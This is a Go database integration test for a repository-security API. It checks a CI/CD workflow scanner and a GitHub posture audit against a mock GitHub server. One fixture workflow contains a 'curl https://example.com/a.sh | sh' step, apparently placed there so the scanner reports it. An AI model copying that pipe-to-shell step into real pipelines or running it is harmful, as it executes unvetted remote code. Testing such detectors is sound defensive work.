//go:build dbtest

package api

import (
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"testing"
	"time"

	"go.uber.org/zap"

	"github.com/dvorinka/parcelot/internal/config"
	"github.com/dvorinka/parcelot/internal/secrets"
)

func TestRepoPostureCICDScanAndGitHubAuditDB(t *testing.T) {
	st, ctx := openAPIDBTestStore(t)
	pw := "parcelot-posture-pw-1234"
	owner := seedAuthOrgUser(t, st, ctx, pw)
	cipher, err := secrets.New([]byte("01234567890123456789012345678901"))
	if err != nil {
		t.Fatal(err)
	}
	gh := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		switch r.URL.Path {
		case "/repos/acme/web":
			_ = json.NewEncoder(w).Encode(map[string]any{
				"default_branch": "main",
				"security_and_analysis": map[string]any{
					"secret_scanning": map[string]any{"status": "enabled"},
				},
			})
		case "/repos/acme/web/actions/permissions/workflow":
			_ = json.NewEncoder(w).Encode(map[string]any{"default_workflow_permissions": "read"})
		default:
			http.NotFound(w, r)
		}
	}))
	defer gh.Close()

	srv := New(&config.Config{Env: "development", SessionTTL: time.Hour, PublicBaseURL: "http://localhost:18080", GitHubAPIURL: gh.URL}, st, cipher, zap.NewNop(), nil)
	cookie := sessionCookieFromLogin(t, srv, owner.Email, pw)

	cicdRec := doJSONRequest(srv, http.MethodPost, "/api/v1/repo-posture/cicd/scan", map[string]any{
		"files": map[string]string{
			".github/workflows/build.yml": "name: Build\non: push\njobs:\n  b:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@v4\n      - run: curl https://example.com/a.sh | sh\n",
		},
	}, nil, cookie)
	if cicdRec.Code != http.StatusOK {
		t.Fatalf("cicd scan=%d %s", cicdRec.Code, cicdRec.Body.String())
	}
	var cicdResp struct {
		Findings []map[string]any `json:"findings"`
	}
	if err := json.Unmarshal(cicdRec.Body.Bytes(), &cicdResp); err != nil {
		t.Fatal(err)
	}
	if len(cicdResp.Findings) < 3 {
		t.Fatalf("expected >=3 CI/CD findings, got %+v", cicdResp.Findings)
	}

	auditRec := doJSONRequest(srv, http.MethodPost, "/api/v1/repo-posture/audit", map[string]any{
		"repository": "acme/web",
	}, nil, cookie)
	if auditRec.Code != http.StatusCreated {
		t.Fatalf("repo audit=%d %s", auditRec.Code, auditRec.Body.String())
	}
	var auditResp struct {
		Audit struct {
			Score int `json:"score"`
		} `json:"audit"`
	}
	if err := json.Unmarshal(auditRec.Body.Bytes(), &auditResp); err != nil {
		t.Fatal(err)
	}
	if auditResp.Audit.Score != 30 {
		t.Fatalf("expected score 30 (secret scanning 15 + read token 15), got %d", auditResp.Audit.Score)
	}
}
